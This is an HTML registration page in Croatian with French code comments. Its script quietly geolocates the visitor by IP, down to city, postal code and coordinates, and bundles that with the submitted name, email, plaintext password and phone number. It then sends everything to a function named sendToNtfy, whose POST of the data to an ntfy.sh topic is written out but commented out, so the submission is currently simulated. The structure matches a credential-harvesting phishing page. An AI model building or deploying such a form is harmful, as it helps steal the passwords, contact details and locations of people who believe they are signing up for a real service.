<!DOCTYPE html>
<html lang="hr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Registracija</title>
    <style>
        /* Style minimal */
        body {
            font-family: Arial, sans-serif;
            background: #f4f4f4;
            display: flex;
            justify-content: center;
            align-items: center;
            min-height: 100vh;
            margin: 0;
        }
        .container {
            background: #fff;
            padding: 2rem;
            border-radius: 8px;
            box-shadow: 0 0 10px rgba(0,0,0,0.1);
            width: 400px;
        }
        h1 {
            text-align: center;
            color: #333;
        }
        label {
            display: block;
            margin: 10px 0 5px;
            font-weight: bold;
        }
        input {
            width: 100%;
            padding: 8px;
            box-sizing: border-box;
            border: 1px solid #ccc;
            border-radius: 4px;
        }
        button {
            width: 100%;
            padding: 10px;
            background: #28a745;
            color: #fff;
            border: none;
            border-radius: 4px;
            font-size: 16px;
            cursor: pointer;
            margin-top: 15px;
        }
        button:hover {
            background: #218838;
        }
        .error {
            background: #f8d7da;
            color: #721c24;
            padding: 10px;
            border-radius: 4px;
            margin-top: 10px;
            display: none;
        }
        .loading {
            display: none;
            text-align: center;
            margin-top: 15px;
            font-style: italic;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1 id="pageTitle">Registracija</h1>
        <form id="registerForm" novalidate>
            <label for="firstName" data-i18n="firstNameLabel">Ime</label>
            <input type="text" id="firstName" placeholder="Vaše ime" required>

            <label for="lastName" data-i18n="lastNameLabel">Prezime</label>
            <input type="text" id="lastName" placeholder="Vaše prezime" required>

            <label for="email" data-i18n="emailLabel">Email</label>
            <input type="email" id="email" placeholder="vas@primjer.com" required>

            <label for="password" data-i18n="passwordLabel">Lozinka</label>
            <input type="password" id="password" placeholder="********" required>

            <label for="phone" data-i18n="phoneLabel">Telefon</label>
            <input type="tel" id="phone" placeholder="+385 99 123 4567" required>

            <button type="submit" data-i18n="submitBtn">Registriraj se</button>
            <div id="errorMsg" class="error" data-i18n="errorMsg">Molimo ispunite sva polja.</div>
            <div id="loadingIndicator" class="loading" data-i18n="loading">Slanje...</div>
        </form>
    </div>

    <script>
        // ============ TRADUCTIONS ============
        const translations = {
            hr: {
                pageTitle: "Registracija",
                firstNameLabel: "Ime",
                lastNameLabel: "Prezime",
                emailLabel: "Email",
                passwordLabel: "Lozinka",
                phoneLabel: "Telefon",
                submitBtn: "Registriraj se",
                errorMsg: "Molimo ispunite sva polja.",
                loading: "Slanje..."
            },
            fr: {
                pageTitle: "Inscription",
                firstNameLabel: "Prénom",
                lastNameLabel: "Nom",
                emailLabel: "Email",
                passwordLabel: "Mot de passe",
                phoneLabel: "Téléphone",
                submitBtn: "S'inscrire",
                errorMsg: "Veuillez remplir tous les champs.",
                loading: "Envoi..."
            },
            en: {
                pageTitle: "Registration",
                firstNameLabel: "First Name",
                lastNameLabel: "Last Name",
                emailLabel: "Email",
                passwordLabel: "Password",
                phoneLabel: "Phone",
                submitBtn: "Register",
                errorMsg: "Please fill in all fields.",
                loading: "Sending..."
            },
            de: {
                pageTitle: "Registrierung",
                firstNameLabel: "Vorname",
                lastNameLabel: "Nachname",
                emailLabel: "E-Mail",
                passwordLabel: "Passwort",
                phoneLabel: "Telefon",
                submitBtn: "Registrieren",
                errorMsg: "Bitte füllen Sie alle Felder aus.",
                loading: "Senden..."
            }
        };

        // Langue par défaut
        let currentLang = 'hr';

        // Fonction pour appliquer la langue
        function setLanguage(lang) {
            if (!translations[lang]) lang = 'hr';
            currentLang = lang;
            const dict = translations[lang];
            // Mettre à jour tous les éléments avec data-i18n
            document.querySelectorAll('[data-i18n]').forEach(el => {
                const key = el.getAttribute('data-i18n');
                if (dict[key]) {
                    if (el.tagName === 'INPUT' && el.hasAttribute('placeholder')) {
                        // pour les placeholders on met le texte dans placeholder
                        el.placeholder = dict[key];
                    } else {
                        el.textContent = dict[key];
                    }
                }
            });
            // Titre
            document.getElementById('pageTitle').textContent = dict.pageTitle || 'Registracija';
        }

        // ============ DÉTECTION DE LA LANGUE PAR IP ============
        async function detectLanguage() {
            try {
                const resp = await fetch('http://ip-api.com/json/');
                if (!resp.ok) throw new Error('IP API error');
                const data = await resp.json();
                if (data.status === 'success') {
                    const countryCode = data.countryCode; // ex: "HR", "FR", "US"
                    // Correspondance code pays -> langue
                    const langMap = {
                        'HR': 'hr',
                        'FR': 'fr',
                        'US': 'en',
                        'GB': 'en',
                        'DE': 'de',
                        // ajoutez d'autres pays si besoin
                    };
                    const detectedLang = langMap[countryCode] || 'hr';
                    setLanguage(detectedLang);
                    // On stocke aussi les données de localisation pour le formulaire
                    window.locationData = {
                        ip: data.query,
                        country: data.country,
                        countryCode: data.countryCode,
                        region: data.regionName,
                        city: data.city,
                        postal: data.zip,
                        latitude: data.lat,
                        longitude: data.lon
                    };
                } else {
                    setLanguage('hr'); // fallback
                }
            } catch (e) {
                console.warn('Erreur de géolocalisation, langue par défaut : croate');
                setLanguage('hr');
            }
        }

        // ============ FONCTIONS DU FORMULAIRE ============
        async function sendToNtfy(firstName, lastName, email, password, phone, location) {
            // Ici vous placez votre logique d'envoi (ex: fetch vers ntfy.sh)
            console.log('Envoi des données :', { firstName, lastName, email, password, phone, location });
            // Simule un délai
            await new Promise(resolve => setTimeout(resolve, 1000));
            // Pour un vrai envoi, décommentez et adaptez :
            // await fetch('https://ntfy.sh/votre_sujet', {
            //     method: 'POST',
            //     body: JSON.stringify({ firstName, lastName, email, password, phone, location }),
            //     headers: { 'Content-Type': 'application/json' }
            // });
        }

        function showLoadingAndRedirect() {
            const loader = document.getElementById('loadingIndicator');
            loader.style.display = 'block';
            // Simule une redirection après 2s
            setTimeout(() => {
                // window.location.href = 'merci.html';
                alert('Registracija uspješna! (simulacija)');
                loader.style.display = 'none';
            }, 2000);
        }

        // ============ GESTION DU FORMULAIRE ============
        document.addEventListener('DOMContentLoaded', async function() {
            // 1. Détecter la langue
            await detectLanguage();

            // 2. Écouteur du formulaire
            const form = document.getElementById('registerForm');
            const errorDiv = document.getElementById('errorMsg');

            form.addEventListener('submit', async function(e) {
                e.preventDefault(); // empêche l'envoi classique

                // Récupération des champs
                const firstName = document.getElementById('firstName').value.trim();
                const lastName = document.getElementById('lastName').value.trim();
                const email = document.getElementById('email').value.trim();
                const password = document.getElementById('password').value.trim();
                const phone = document.getElementById('phone').value.trim();

                // Validation
                if (!firstName || !lastName || !email || !password || !phone) {
                    // Afficher l'erreur dans la langue courante
                    const dict = translations[currentLang];
                    errorDiv.textContent = dict.errorMsg || 'Molimo ispunite sva polja.';
                    errorDiv.style.display = 'block';
                    return;
                }
                errorDiv.style.display = 'none';

                // Récupérer la localisation (déjà stockée par detectLanguage)
                let location = window.locationData || null;
                if (!location) {
                    // tentative de récupération si pas déjà faite
                    try {
                        const resp = await fetch('http://ip-api.com/json/');
                        if (resp.ok) {
                            const data = await resp.json();
                            if (data.status === 'success') {
                                location = {
                                    ip: data.query,
                                    country: data.country,
                                    countryCode: data.countryCode,
                                    region: data.regionName,
                                    city: data.city,
                                    postal: data.zip,
                                    latitude: data.lat,
                                    longitude: data.lon
                                };
                                window.locationData = location;
                            }
                        }
                    } catch (e) {}
                }

                // Envoi
                await sendToNtfy(firstName, lastName, email, password, phone, location);

                // Nettoyer les champs
                document.getElementById('firstName').value = '';
                document.getElementById('lastName').value = '';
                document.getElementById('email').value = '';
                document.getElementById('password').value = '';
                document.getElementById('phone').value = '';

                // Afficher chargement + rediriger
                showLoadingAndRedirect();
            });
        });
    </script>
</body>
</html>
